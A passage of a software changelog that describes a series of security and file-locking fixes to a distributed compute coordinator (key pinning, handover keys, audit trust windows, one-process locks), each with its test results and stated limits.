- One item per rule the signed report names, sorted by name; `results` is how many of the period's report entries name it; `means` comes from `tasks.AGREE_RULE_TEXT`. A period where nothing was compared (only exact SHA-256 jobs, or AI answers nobody re-checked) gets `[]`.
- `add` refuses a report naming a rule this code can't describe ("update the code"), so the page never shows a name nobody can look up.
- `check` (CI) requires the field, refuses a malformed one (unsorted, a rule twice, a name unlike the ledger's, a count that isn't a whole number ≥ 1, a meaning longer than 80 characters or with control codes), and re-derives it from the signed report like every other number on the page; a published rule this code doesn't know is flagged instead of vouched for.
- The page shows "Answers compared under: collapse-whitespace-v1 (equal after collapsing whitespace), 38 results", built with `textContent` and only for rule names matching the same pattern, plus an FAQ answer on what a rule is.

Nothing is published yet, so there are no older index entries to carry over. Reports, copies and the ledger are unchanged. 24 tests in `tests/test_reports_rules.py`, 22 failing on the old code; 12 of 12 deliberate breakages caught. Software only.

## Trust is earned again after a long gap (0.5.117, `audit-tier-v2`)

Under `audit-tier-v1` a rig's checked results counted for life. Shown on the old code, in-process: a rig that passed its checks, went silent for 400 days and came back was still `established` and re-checked at the low base rate, the same as a rig checked yesterday. That is the rig most likely to have changed hands, had its key copied, or had its model file swapped while nobody was looking.

Now only checks on results accepted in the last `AUDIT_TRUST_DAYS` days (default 30) count towards leaving `new`:

- The ledger counts `checks_passed_recent` next to the lifetime `checks_passed` (one query, same index), as of the coordinator's clock; the tier, the audit rate at submit, hidden tests aimed at a tier, `AUDITOR_PICK=trusted-first` and `TIEBREAK_DECIDES=established-only` all use it.
- **Strikes still count for life**; old good checks never outweigh one.
- A rig that does very little work stays `new` (checked at `AUDIT_RATE_NEW`) until it has enough recent checks. A busy honest rig never notices: at the base rate it passes far more than 5 checks a month.
- The operator's trust view (`/v1/workers/<id>/trust`) shows both counts, `checks_counted_for_days`, and a `tier_note` when a rig with enough checks in its life is `new` because they're old. `/v1/audits` lists the window. Rigs never see any of it.
- `AUDIT_TRUST_DAYS=0` gives back `audit-tier-v1` exactly, name included (a policy name never changes meaning); `1`-`3650` otherwise.

Like v1 it changes how often a rig is checked, never its points, though more re-checks do mean more audit jobs for other rigs. 10 tests in `tests/test_trust_window.py` (9 fail on the old code; the 10th checks a rig with recent checks is unchanged); 3 older tests in `tests/test_audit_policy.py` updated on purpose (the policy is now called `audit-tier-v2` and the counts include `checks_passed_recent`). 13 of 13 deliberate breakages caught. Software only.

## First contact with a coordinator on another machine (0.5.118, `first-contact-v1`)

Threat model #9, "first-contact pinning trusts the first answer". Shown on the old code, with the real worker against a fake coordinator at `https://coord.example.org` and at `http://192.168.1.20:8000 --allow-plain-http`: a rig with nothing pinned and no `--coordinator-key` pinned the impostor's key, then **sent it the one-time enrollment code** (which the impostor could redeem on the real coordinator) and asked it for work.

Now, on a rig's **first** run against a coordinator that isn't on this machine:

- **With the key** (`--coordinator-key` or `BNH_COORDINATOR_KEY`): as before, pinned.
- **With the fingerprint** the operator read out (`--expect-fingerprint c2fd-5b3e-f154-38bc`; any case, with or without dashes or spaces): the served key is pinned only if its fingerprint matches; otherwise the worker stops before pinning or sending anything else.
- **With `--trust-first-contact`** (test labs only): the old trust-on-first-use, with a louder note to compare the fingerprint.
- **With none of these:** the worker stops before sending a single request and says how to get the key.

A coordinator on this machine (`127.0.0.1`, `::1`, `localhost`) keeps trust on first use, so the Quick start is unchanged. Later runs use the pin and need nothing extra; a pin still wins over a new key without a signed handover. `--expect-fingerprint` always has to agree with the key the rig ends up trusting: a key given alongside, an earlier pin, or the new key after a signed rotation.

The operator side: `python -m app.workers enroll` now prints, on stderr under the code, `BNH_COORDINATOR_KEY=<public key>` and its fingerprint, so the code and the key go to the rig in the same private message. It reads the signing key only if it exists (`COORDINATOR_SIGNING_KEY_FILE`, else next to `--db`), never creates one, and prints only the public half; stdout is still just the code, so `CODE=$(python -m app.workers enroll ...)` works as before.

Proof: 27 tests in `tests/test_first_contact.py`, 23 failing on the old code (the other 4 check what must not change: a coordinator on this machine, the given key, a pin against a new key). 17 deliberate breaks, 16 caught; the 17th (`load` swapped for `load_or_create` after the file is known to exist) changes nothing. Also run for real: coordinator under uvicorn on `0.0.0.0`, worker on this container's network address over plain http: no key → stopped, nothing pinned; wrong fingerprint → stopped; right fingerprint (typed `C2FD5B3EF15438BC`) → pinned, enrolled, demo job accepted; second run with nothing extra → used the pin.

Limits: a 16-hex fingerprint is 64 bits; making a key that matches one takes about 2^64 tries, far beyond a casual attacker but not a reason to skip the full key when you can paste it. On this machine trust on first use stays (another local account could start a fake coordinator on the port first; `secret-file-v1` already keeps the pin itself owner-only). Software only.

## The handover key goes with the code (0.5.119, `handover-handout-v1`)

Threat model #9, planned fix "give them the handover key too". The offline handover key is for one moment: the coordinator's signing key was stolen and you move every rig to a new key with a handover the thief can't sign. Rigs used to learn the handover key only from the coordinator's own announcement, which is signed by the coordinator key, so the thief can sign one too.

Shown on 0.5.118 with the real worker, coordinator and key tools: a rig enrolled while the theft was still unnoticed was given the right `BNH_COORDINATOR_KEY` by `enroll` (as `first-contact-v1` asks), its next run reached a look-alike server holding a copy of the key, and it pinned the **thief's** handover key. When you then rotated with your real stick, that rig refused ("not signed by the pinned handover key"); when the thief rotated to a key of their own, it followed.

Now `python -m app.workers enroll` prints, under the code and the coordinator key:

    BNH_HANDOVER_KEY=<64 hex characters>
    handover fingerprint xxxx-xxxx-xxxx-xxxx (...; handover-handout-v1)

- Read exactly as the coordinator reads `COORDINATOR_HANDOVER_PUBLIC_KEY`, `prototype/.env` included (before, `enroll` read only the shell's environment, so it also missed a `COORDINATOR_SIGNING_KEY_FILE` kept in `.env`; it now honours both).
- Never handed out: a value the coordinator would refuse to start with (not a public key; or the coordinator's current or a retired signing key, which would make the stick pointless). `enroll` says why instead. With nothing set it says how to make the key. The code is issued either way, and stdout is still only the code.
- The rig pins it before talking to any server (`--handover-key`/`BNH_HANDOVER_KEY` already did that); a different announced key is then ignored with "Keeping the pinned one; ask the operator". The worker code is unchanged.

Same rig after the change: kept your handover key, followed your rescue rotation, refused the thief's. Proof: 11 tests in `tests/test_handover_handout.py`, 10 fail on the old code (the 11th checks nothing private from the stick is printed); 14 deliberate breaks, 12 caught, the other 2 change nothing observable (an error message that never echoes its input, and a no-op rewrite); a real CLI run in a fresh copy with the key only in `.env`. Limits: rigs enrolled before you set the key still learn it from the coordinator's announcement (fine while the signing key is safe); a rig given neither key and only `--expect-fingerprint` also learns it that way. Software only.

## Spelling variants of an owner label (0.5.120, `owner-near-v1`)

Threat model #2 (one person, many rigs). Since `owner-name-v2` a label that *reads the same* as an existing one (`Bob`, `b0b`, `bob_` beside `bob`) is refused. A spelling variant was not: shown on 0.5.119, in-process, a code for `bobby` beside a rig of `bob` was made without a word (API `200`; the CLI printed only the code and `owner=bobby`), and `bobby`'s rig was then handed the hidden re-run of `bob`'s AI answer and "confirmed" it, as a second person.

Now, when you make a code for a label nobody has used yet, you are shown the existing labels it is close to, with how many rigs each has:

    $ python -m app.workers enroll --owner bobby
    bnhe_...                                   (stdout: still only the code)
    owner=bobby expires_at=... (single use; share it privately)
    'bobby' is close to an existing owner label: 'bob' (2 rigs): one starts with the other. If it's the same person, leave this code unused and make one for 'bob' instead, so their rigs never check each other. If it's someone else, or you split one person's rigs on purpose for a test, nothing to do (owner-near-v1).

`POST /v1/enrollments` returns the same as `near_owners` (`[{"owner", "rigs", "why"}]`, at most 5, `near_owners_total` when there are more), `near_notice` and `near_rule`. Close means, after letter case, `. _ -` and look-alikes are set aside:

| `why` | Example |
|---|---|
| `starts-with` (shorter at least 3 letters) | `bob` / `bobby` / `bob-smith`, `dan` / `daniel` |
| `doubled-letters` | `boby` / `bobby`, `ana` / `anna` |
| `number-at-end` | `bob` / `bob2` / `bob-12`, `owner-gpu0` / `owner-gpu1` |
| `one-letter` added, dropped, changed or swapped (both at least 5 letters) | `alice` / `alcie` / `alise` |

`bob` / `rob` and `tom` / `tim` are not hinted (short names one letter apart are usually two people). `python -m app.workers near` lists such pairs already in the ledger, one per line, printed safely; it only reads.

**A hint, never a refusal**, and operator health doesn't change: two people can have close names (`marta` / `maria` is hinted), and this README's own two-card test setup splits one person as `owner-gpu0` / `owner-gpu1` on purpose. A label already used (you made a code for it before) brings no hint, so a person's second rig doesn't repeat it. Proof: 38 tests in `tests/test_owner_near.py`, 37 fail on the old code (the 38th checks operator health stays quiet); 17 deliberate breaks, all caught. Limits: a person who gives a genuinely different name (`bob` and `rob`) is still a second person; labels remain only as good as your hand-out. Software only.

## One coordinator per ledger (0.5.121, `one-coordinator-v1`)

Code audit, fifty-seventh pass: **more than one coordinator process on the same ledger.** Several protections live in the coordinator's memory, not in the ledger: the request limit and the lock-out after wrong tokens, the guess slots behind it, the public counts taken once per window, the browser refusals, the model files each rig said it has, the clock-step watch and the timer that releases held re-checks. Each process has its own copy, and nothing stopped a second one. Shown on 0.5.120 with a real `uvicorn app.main:app --workers 4` (an easy flag to add "for speed"): **200 wrong operator tokens, 40 checked** (`403`) instead of 10, because each of the 4 processes counted its own 10. A second `uvicorn` on another port, or a service started next to one in a terminal, did the same.

Now a serving coordinator holds an exclusive lock on `<ledger>.coordinator.lock` (owner-only, holds `pid=... since=...`) from start-up to shutdown, and a second one on the same ledger refuses to start:

    coordinator not started: another coordinator is already running on this ledger (process 25009,
    started 2026-12-05T12:14:00Z). Run one coordinator per ledger: stop the other one first, or give
    this one its own DATABASE_PATH. With uvicorn, leave out --workers (or use --workers 1): ...

- **`--workers 4`:** uvicorn 0.54 stops the whole server when one of its processes fails to start ("Child process ... failed to start, stopping the parent process"); the reason is in the log just above. Its own exit code is still 0.
- **Nothing to clean up:** the operating system drops the lock when the process ends, even after a crash or `kill -9` (tested), so a restart always works.
- **Operator tools are unaffected:** `app.workers`, `app.incident`, report signing, backups and the rest open the ledger as before (they use the separate shared lock from `backup-restore-v1`).
- **Operator health** shows `one_coordinator` (`held`, and why not); the public `/health` doesn't.
- **The lock file is checked like the other files next to the ledger:** a planted link, a pipe, or a file other users can change is refused before it's locked or written, and a note in it that isn't exactly `pid=... since=...` is never printed (a test plants escape codes there).

After: the same `--workers 4` run stops with the message above; one process: 200 wrong tokens, 10 checked. Proof: 13 tests in `tests/test_one_coordinator.py` (two of them start real uvicorn servers), 11 fail on the old code (6 because a second coordinator started or the health field was missing, 5 because the lock module didn't exist); the other 2 check what must stay true (operator tools still open the ledger; the public health page doesn't mention it). 14 deliberate breaks, 13 caught; the 14th (dropping `O_CLOEXEC`) changes nothing, because Python never passes new files to child programs anyway. **Limits:** advisory `flock`, same machine only: two coordinators on two machines sharing a network drive are not stopped, and on Windows no lock is taken (health says so). Taken at start-up (the ASGI lifespan), so `uvicorn --lifespan off` skips it (health says so). A service manager set to restart on *every* exit would keep retrying and failing with the same message. Software only.

## One pool command at a time (0.5.122, `pool-lock-v1`)

Code audit, fifty-eighth pass: **two `challenge_pool` commands on the same pool file at once.** Every command that changes the private pool reads the whole file, changes its own copy in memory, and writes the whole file back; nothing stopped a second one in between (a scheduled `issue` and an `add` by hand, or two `issue` runs). Shown on 0.5.121 with real processes against a slow fake coordinator (1.5 s per reply), pool of 2 tests, three runs:

- **The same hidden tests sent twice:** two `issue --count 2` runs both sent both tests (4 hidden tests out of a pool of 2, each known answer sent twice), and the pool kept only 2 "used" records.
- **Added tests written away:** an `add` of 5 tests in the middle printed "Added 5 test(s); 5 ready in the pool", and the next save by `issue` threw all 5 away (0 ready afterwards, every run). You'd believe you had 5 fresh tests in stock.
- **A crash, and a risk of a half-written pool:** every save used the same temporary file `<pool>.tmp`, so a second save deleted and re-made it while the first was still writing, and the first then swapped the *second's* file into place and crashed with a traceback.

Now `add`, `make-demo`, `stamp-model`, `issue`, `issue-leads` and `reclaim` (dry runs too) hold an exclusive lock on `<pool>.lock` from reading the pool to their last write, and a second one stops at once without touching anything:

    Refusing: another challenge_pool command is using this pool file (process 2247, started
    2026-12-05T13:13:19Z). Wait for it to finish, then run this one again: two at once could send
    the same hidden test twice or lose tests you just added. Nothing was changed. Lock file: ...

- **`status` still works** while another command runs: it only reads, and the pool file is always swapped in whole.
- **Each save has its own temporary file** (owner-only, removed if the write fails), so no process can swap in another's file. `init` checks "already exists?" again under the lock, so two `init`s can't both write.
- **Nothing to clean up:** the operating system drops the lock when the command ends, even after a crash or `kill -9` (tested). `issue-leads` calls `issue` once per lead in the same process and takes the lock once.
- **The lock file is checked like the coordinator's:** owner-only, a planted link or a file other users can change is refused (its target untouched), and a note in it that isn't exactly `pid=... since=...` is never printed (a test plants escape codes there). A missing pool gets the usual "make one with `init` first" and leaves no lock file behind.

After: the same three runs sent each test once, `add` was refused with the message above (and worked when run again), no traceback, no stray files. Proof: 27 tests in `tests/test_pool_lock.py`, most running the second command as a real process at the exact moment the first is waiting on the coordinator or between its read and its write; **24 fail on the old code**, the other 3 check what must stay true (`status` reads during a run, the lock is free after a refusal, a missing pool's message). 20 deliberate breaks of the new code, **20 caught**. **Limits:** advisory `flock`, same machine only; no lock on Windows; not reliable for a pool on a network drive; something that writes the pool file without this tool (an editor, your own script) isn't stopped. A cron job that collides with a hand-run command skips that turn (exit 2) rather than waiting. Software only.

## One key rotation at a time, never while the coordinator runs (0.5.123, `key-lock-v1`)

Code audit, fifty-ninth pass: **`key_rotation rotate` against a running coordinator, and two rotations at once.** A rotation reads the handover history and the current key, writes the new key to `<key>.next`, writes the history back with one more handover, and swaps the new key in. The instructions said "stop the coordinator first", but nothing checked, and nothing stopped a second `rotate`. Shown on 0.5.122:

- **Rotating under a running coordinator:** with a real uvicorn coordinator serving, `rotate` printed `rotated 14df-... -> 984d-...` and exit 0. The coordinator kept serving `14df-...` with 0 handovers and signed a job queued right after with it: the key the rotation had just retired, perhaps because it was stolen. That lasts until someone restarts the coordinator.
- **Two rotations overlapping, a handover lost:** the first slowed while saving its history (a slow disk), the second read the history before the first saved it and the key after the first swapped it in. Both printed "rotated"; the history ended up holding only the second handover. The first key's private half was already deleted, so every rig pinned to it would stop with "key CHANGED without a valid signed handover" and need its key by hand.
- **Two rotations overlapping, a key that exists nowhere:** the first printed `rotated 23c5-... -> bb43-...` and `bb43`'s public key to hand to rigs, but the key file ended up as the second run's key (`1892-...`), and the second crashed with a traceback, because both saved through `<history>.tmp`.
- **Two workers on one rig:** the rig runs one worker per card, and both keep the pinned coordinator key in `data/coordinator.pub`. When both follow the same handover at the same moment, both swap the pin through `<pin>.tmp`: 260 of 600 such overlapping swaps crashed with `FileNotFoundError` or `FileExistsError`.

Now, with one lock file per signing key, `<key>.lock`:

- **A serving coordinator holds a shared lock** from start to stop. Several coordinators on one key (some test setups) still start.
- **`rotate` holds it exclusively for its whole run** and stops at once, changing nothing, while any coordinator serves with the key or another rotation runs:

      error: a coordinator is running with this signing key (process 626, started 2026-12-05T14:13:46Z).
      Stop it first, then rotate, then start it again: a running coordinator keeps the old key in
      memory and would go on serving it and signing jobs with it after the rotation retired it.
      Nothing was changed. Lock file: ...

- **A coordinator refuses to start during a rotation** ("a key rotation is running on this signing key ... start the coordinator again"), and also if its key file changed between loading it and taking the lock (a rotation slipped in while it was starting).
- **The history file and the worker's pinned key are saved through temporary files of their own** (removed if the write fails), so two savers never move each other's file.
- **Operator health** shows `signing_key_lock` (`held`, and why not). Nothing to clean up: the operating system drops the lock when the process ends, even after `kill -9` (tested). The lock file is owner-only, a planted link or a file others can change is refused (target untouched), and only a note exactly like `pid=... since=... role=coordinator` is ever printed.

After: the rotation under a running coordinator is refused and the coordinator keeps serving the one key on disk; the overlapping rotations give one handover and one clean refusal, and the key printed is the key on disk; 0 of 600 pin swaps fail. Proof: 18 tests in `tests/test_key_lock.py` (one with a real uvicorn, several with real second processes started at the exact moment the first is between reading and writing), **16 fail on the old code**; the other 2 check what must stay true (the lock is free after `kill -9`, the note pattern is strict). 20 deliberate breaks of the new code, **20 caught** (the first run missed one: health claiming a lock it no longer held; a test now checks it). **Limits:** advisory `flock`, same machine only; no lock on Windows or for a key on a network drive; `uvicorn --lifespan off` skips the coordinator's side; a script of your own that reads the key without this lock and a key file replaced by hand aren't stopped (`rewards report --sign` and `key_rotation show` take it since 0.5.124, `key-read-v1` below). Software only.

## Signing a report or showing the key never overlaps a rotation (0.5.124, `key-read-v1`)

Code audit, sixtieth pass: **the tools that read the coordinator's signing key while a rotation runs.** 0.5.123 stopped a rotation from running under a coordinator, but two other tools read the same key file without the lock: `python -m app.rewards report --sign` and `python -m app.key_rotation show`. Shown on 0.5.123 with real processes, a `rotate` paused between saving its handover and swapping the new key in (a slow disk is enough):

- **`rewards report --sign`** printed `wrote report.json ... signed_by=04b8-...` and exit 0. That is the key the rotation was retiring. The ledger recorded the period as signed, and `publish_report` would later refuse the report: "signed by 04b8-..., a key handed over at 1796483454, but the period ends at 1796483455: a retired key can't have signed it (old key stolen or kept?)". If you rotated *because* the key might be stolen, the report also looks exactly like one the thief signed.
- **`key_rotation show`** said "a rotation was interrupted; run `python -m app.key_rotation rotate` to finish it" while the rotation was still running.
- And the rotation's own time (`rotated_at`) was read *before* it took the lock, so a report signed with the old key in that gap could end a second after `rotated_at`, with the same refusal at publish time.

Now:

- **Both tools hold the key's shared lock while they read it** (`key_lock.reading()`). During a rotation they stop at once:

      a key rotation is running on this signing key (process 556, started 2026-12-05T15:12:20Z).
      Wait for it to finish, then try again: a report signed now would carry the key being retired,
      and the public logbook would refuse it. Nothing was signed or recorded. Lock file: ...

- **A rotation refuses while one of them reads the key** ("a reward report is being signed with this key (process ...). Wait a moment and rotate again ... Nothing was changed."). A coordinator and any number of readers share the lock, so signing beside a running coordinator works as before.
- **A reader that finds the lock free writes its own note; one that finds a coordinator there leaves the coordinator's note alone**, so a later refusal still says "a coordinator is running" and not "a report is being signed" by a process long gone.
- **`rotate` reads the clock once it holds the lock**, so a report signed just before it always ends at or before `rotated_at`.
- **`--sign` loads the key without ever creating one**, even if the file disappears between the "file exists" check and the read.

After: the same paused rotation, `report --sign` → exit 2 with the message above, no file written, no signed period recorded; `show` → "a key rotation is running"; the rotation finishes and a report signed afterwards uses the new key and passes the publish check. Proof: 22 tests in `tests/test_key_read.py` (real second processes, one of them a real `rotate` paused at exactly that moment), **15 fail on the old code**; the other 7 check what must stay true. 16 deliberate breaks of the new code, **15 caught**; the one missed (`load` back to `load_or_create`) changes nothing unless the key file is deleted in the instant between two lines. **Limits:** same as `key-lock-v1` (advisory `flock`, one machine, nothing on Windows); `GET /v1/rewards/report?sign=true` signs with the coordinator's key in memory, which the coordinator's own lock already covers; a script of your own that reads the key isn't stopped. Software only.

## One `publish_report` change at a time (0.5.125, `publish-lock-v1`)

Code audit, sixty-first pass: **two `publish_report` commands changing the public logbook at once.** `add` checks a period against what is already published (no overlap, after the last one, no gap, history unchanged, key allowed by the published key history), then writes the period's folder and `reports/index.json`. Nothing stopped a second `add` (or a `keys`) from passing the same checks against the same old index. Shown on 0.5.124 with real processes, the first `add` paused after its checks (a slow disk is enough):

- **Two different reports for overlapping periods** (`[UNTIL, T0+400)` and `[UNTIL, T0+500)`) both printed `published ...` and exit 0. `publish_report check` (and so CI) then refused the folder: "overlaps the period before it" and "'previous' doesn't name the period before it". Published periods are never replaced, so the only way out was deleting one by hand.
- **The same `add` twice:** both copied into the same staging folder, and the second ended in a Python traceback (`OSError: [Errno 39] Directory not empty`) after the first had published.
- **The index went through one fixed temporary name** (`index.json.partial`) shared by every run, so one run could swap in another's half-written index, and a link planted under that name sent the index into another file and then became `index.json` itself.

Now:

- **`add` and `keys` hold an exclusive lock on `<folder>.lock`** (`reports.lock` next to `reports/`, listed in the repo's `.gitignore`, so it is never committed or published) from their first check to their last write. A second one stops at once and changes nothing:

      refused: another publish_report command is changing this reports folder (`publish_report add`,
      process 805, started 2026-12-05T16:12:42Z). Wait for it to finish, then run this one again: two
      at once could publish overlapping periods that can never be taken back. Nothing was changed.

- **`check` and `add --dry-run` don't lock**: they only read, and every file is swapped in whole.
- **The index and key history are written through temporary files of their own** (removed if the write fails), readable by everyone as before (`0644`).
- Same lock-file rules as the other locks: owner-only, a planted link or a file others can change is refused (target untouched), only a strict `pid=... since=... cmd=add|keys` note is ever printed, and the operating system drops the lock when the process ends, even after `kill -9`.

After: the same two runs give one `published` and one clean `refused` (exit 2), and `check` passes. Proof: 18 tests in `tests/test_publish_lock.py` (real second processes started while the first is between its checks and its writes), **12 fail on the old code**; the other 6 check what must stay true (`check` and `--dry-run` still read, the lock is freed after `kill -9`, after a refusal and after success, no lock where the system has none). 14 deliberate breaks of the new code, **14 caught**. **Limits:** advisory `flock`, same machine only; nothing on Windows or for a folder on a network drive. Two people publishing from two different clones aren't stopped: that shows up as a merge conflict on `reports/index.json` in the pull request, and CI's `check` refuses the result. Software only.

## One `model_registry pin` at a time (0.5.126, `registry-lock-v1`)

Code audit, sixty-second pass: **two `model_registry pin` commands at once.** `pin` read the registry, hashed the model file (seconds for 400 MB, much longer for a bigger file), then wrote the whole registry back from what it had read. Shown on 0.5.125 with real processes, the first pin paused after hashing (a big file is enough):

- **Two pins of two different models** both printed `pinned ...` and exit 0, but the one that wrote last put back the registry it had read before the other's pin. `list` then showed `a PINNED`, `b unpinned`. Jobs for `b` are refused as "not pinned" with nothing to say why.
- **Two pins of the same model with two different files, neither with `--replace`,** both printed `pinned ...`. The later write silently replaced the earlier pin, which `--replace` exists to stop, and the other terminal showed a sha256 that isn't the pinned one. Hidden-test answers are tied to the pinned file (0.5.96), so answers made from the file that terminal named would all be wasted.

Now:

- **`pin` hashes first, without the lock and without changing anything,** then takes an exclusive lock on `<registry>.lock` (`models/registry.json.lock`, listed in `prototype/.gitignore`). Holding it, it reads the registry again, checks again (model still listed, no different pin unless `--replace`) and writes. An unknown model is still refused before any hashing.
- **The lock is held for milliseconds, so a second pin waits for it** (up to 10 seconds) instead of making you hash a big file again. If it's still held after that (a stuck process), it stops and changes nothing (example):

      not pinned: another model_registry pin is changing this registry (`model_registry pin`, process 4121,
      started 2026-12-05T17:20:03Z) and hasn't finished after 10 seconds. Check it isn't stuck, then run
      this one again: two at once can undo a pin. Nothing was changed. Lock file: ...

- **Readers never wait**: `list`, `verify`, the coordinator and `challenge_pool` read the registry without the lock, because it is always swapped in whole.
- Same lock-file rules as the other locks: owner-only, a planted link or a file others can change is refused (target untouched), only a strict `pid=... since=... cmd=pin` note is ever printed, and the operating system drops the lock when the process ends, even after `kill -9`.

After: the same runs give both models pinned, and for the same model one `pinned` and one `not pinned: a is already pinned to a different file (sha256 <the one that won>); use --replace`. Proof: 19 tests in `tests/test_registry_lock.py` (real second processes started while the first is hashing or writing), **9 fail on the old code**; the other 10 check what must stay true (the same file pinned twice is fine, `--replace` still works and the last terminal is right, readers don't wait, the lock is freed after `kill -9`, after a refusal and after success, the hash runs without the lock). 15 deliberate breaks of the new code, **15 caught**. **Limits:** advisory `flock`, same machine only; nothing on Windows or for a registry on a network drive; an editor or a script of your own that writes the registry isn't stopped. Software only: no model was downloaded or run.

## One `meme_gallery add` at a time (0.5.127, `gallery-lock-v1`)

Code audit, sixty-third pass: **two `meme_gallery add` commands at once** (two terminals, or a script adding a batch of approved memes in parallel). `add` checked the gallery, checked the new name wasn't taken and read `assets/memes/gallery.json`, then wrote the cleaned picture and the whole list back from what it had read. Shown on 0.5.126 with real processes, the first `add` paused just before its first write:

- **Two adds with two different names** both printed `added ...` and exit 0 (the second even said `gallery check: ok`), but the one that wrote last put back the list it had read before the other's write. `boat-b.png` sat in `assets/memes/` unlisted, so `meme_gallery check` (and CI) refused the push; and the picture would be public on GitHub the moment anyone pushed it anyway.
- **Two adds with the same name** both passed the "already in the gallery folder" check and both printed `added boat.png` and `gallery check: ok`. The second picture was silently replaced by the first and its alt text was gone. Nothing anywhere said so.

Now:

- **`add` reads and cleans the new picture first, without the lock and without changing anything** (bad names, bad text and damaged or missing files are still refused before the lock is touched), then takes an exclusive lock on `<site root>/.meme-gallery.lock` (top of the repo, outside `assets/`, listed in the root `.gitignore`, so never committed or put on the site). Holding it, it checks the gallery, the name and the 60-meme limit, writes, and checks again.
- **The lock is held for well under a second, so a second `add` waits for it** (up to 10 seconds) instead of failing. If it's still held after that (a stuck process), it stops and changes nothing (example):

      not added: another meme_gallery add is changing this gallery (`meme_gallery add`, process 4121,
      started 2026-12-05T18:20:03Z) and hasn't finished after 10 seconds. Check it isn't stuck, then run
      this one again: two at once can drop a picture from the list or replace one. Nothing was changed. ...

- **`check` and `inspect` never wait**: both files are swapped in whole, so they never see half a file.
- Same lock-file rules as the other locks: owner-only, a planted link, a pipe or a file others can change is refused (target untouched), only a strict `pid=... since=... cmd=add` note is ever printed, and the operating system drops the lock when the process ends, even after `kill -9`.

After: the same runs give both pictures listed (`check` ok), and for the same name one `added boat.png` and one `not added: boat.png is already in the gallery folder; pick another --name` (exit 2), with the first picture and its alt text kept. Proof: 22 tests in `tests/test_gallery_lock.py` (real second processes started while the first is about to write), **8 fail on the old code**; the other 14 check what must stay true (the lock is freed after `kill -9`, after a refusal, after success and after a failed write, `check` and `inspect` don't wait, bad input never touches the lock, the picture is cleaned without the lock, the gallery is checked again under it). 16 deliberate breaks of the new code, **16 caught** (a 17th, reading the list early but never using it, changes nothing). **Limits:** advisory `flock`, same machine only; nothing on Windows or for a folder on a network drive; a picture copied into the folder by hand or an editor saving `gallery.json` isn't stopped (CI's `check` still catches an unlisted or uncleaned picture); two people adding from two different clones show up as a merge conflict on `gallery.json`. Software only.

## One `release sign` at a time (0.5.128, `release-lock-v1`)

Code audit, sixty-fourth pass: **two `release sign` commands on the same release at once** (a shared signing machine, or one person signing a rehearsal release with two keys in two terminals). `sign` read `release.sigs.json`, checked it, added its own signature and wrote the whole file back from what it had read. Shown on 0.5.127 with real processes, the first signer paused just before writing:

- **alice had signed; bob and carol then signed at once.** Both printed `Signed as ...` and exit 0, but the file kept only alice and bob. Carol's signature was gone, with nothing to say so: a 2-of-3 release can look a signature short, or carol believes she signed a release that doesn't carry her name.
- **The first two signers at once** (no signature file yet): one printed `Signed`, the other crashed with a raw Python traceback (`FileExistsError`).
- **The same signer twice at once** both printed `Signed` (the "already signed" check had read an out-of-date file).

Now:

- **`sign` does the harmless part first, without the lock**: checks the name and the release, loads the key and makes the signature (it covers only the release, never the signature file). Bad input is still refused before the lock is touched.
- **Then it takes an exclusive lock on `<signature file>.lock`** (`release.sigs.json.lock` next to the signature file, also with `--sigs`; ignored by git through `*.sigs.json.lock` in the root `.gitignore`). Holding it, it reads the signature file again, checks it still belongs to this release and that this name or key hasn't signed yet, and writes.
- **The lock is held for milliseconds, so a second signer waits for it** (up to 10 seconds). If it's still held after that (a stuck process), it stops and changes nothing (example):

      error: another release sign is changing this signature file (`release sign`, process 4121,
      started 2026-12-05T19:20:03Z) and hasn't finished after 10 seconds. Check it isn't stuck, then
      sign again: two at once can drop a signature. Nothing was changed. Lock file: ...

- **A signature file created meanwhile by something that doesn't take the lock** (an editor, a script of your own) is never overwritten: `... appeared while signing; nothing was changed, sign again` (exit 2) instead of a traceback.
- **`verify` never waits**: the signature file is always swapped in whole.
- Same lock-file rules as the other locks: owner-only, a planted link, a pipe or a file others can change is refused (target untouched), only a strict `pid=... since=... cmd=sign` note is ever printed, and the operating system drops the lock when the process ends, even after `kill -9`.

After: the same runs keep all three signatures (alice, bob, carol); the first two signers at once both sign, no traceback; the same signer twice gives one `Signed as bob` and one `error: bob has already signed this release` (exit 2). Proof: 20 tests in `tests/test_release_lock.py` (real second processes started while the first is about to write), **14 fail on the old code**; the other 6 check what must stay true (the lock is freed after `kill -9`, after success and after a refusal, `verify` doesn't wait, bad input is refused before the lock, git ignores the lock file, the wait is bounded). 15 deliberate breaks of the new code, **15 caught**. **Limits:** advisory `flock`, same machine only; nothing on Windows or for a folder on a network drive. Signers who each sign on their own computer and combine the file through git aren't covered by this: that shows up as a merge conflict on `release.sigs.json`. No real signer keys exist yet and no release has been signed. Software only.

## `rewards report --out` never overwrites (0.5.129, `report-out-v1`)

Code audit, sixty-fifth pass: **where `python -m app.rewards report --out <file>` writes.** Every other tool that saves a result refuses to overwrite; this one wrote with a plain `write_text`. Shown on 0.5.128 with real runs:

- **The same `--out` name for the next period** (`--out period-1.json` twice, a habit or a re-run from shell history) printed `wrote period-1.json ... signed_by=...`, exit 0, and **period 1's signed report was gone**, replaced by period 2's.
- **An `--out` that was a link** wrote the report into the file it pointed at (here, a notes file).
- **A folder that didn't exist** (a typo) crashed with a Python traceback *after* the ledger had recorded the period as signed: a signature made, recorded and lost.
- **`--out` naming the ledger itself** (`--out data/prototype.sqlite3`, an easy tab-completion slip) replaced the whole ledger with JSON.

Now (`app/out_file.py`):

- **Checked before anything is built, signed or recorded**: the name must not exist in any form (file, folder, link, even a link to nothing) and its folder must exist. Otherwise one line, exit 2, nothing changed:

      not written: reports/period-1.json already exists (a file); pick another --out name or move
      the old one away. Nothing was signed or changed.

- **Whole or not at all**: the report is written under a temporary name of its own in the same folder (`.period-1.json.<random>.partial`), flushed to disk and made readable by others (0644, it gets published), *then* the signature is recorded, *then* the file gets its real name with a hard link, which never replaces an existing name. A full disk while writing records nothing and leaves nothing behind (plain message, no traceback).
- **A file that appears in the moment between** (an editor saving there) is kept as it is: `... appeared while the report was being made ...; it was kept as it is. The period is recorded as signed in the ledger; that is harmless (it only stops later writes into the period). Sign it again with another --out.`
- **A folder without hard links** (a FAT-formatted USB stick) falls back to creating the name exclusively (never overwriting, no links followed). Only there can a power cut mid-write leave a short file, which `rewards verify` refuses.
- Printing to the screen (no `--out`) is unchanged and gives exactly the same bytes as the file.

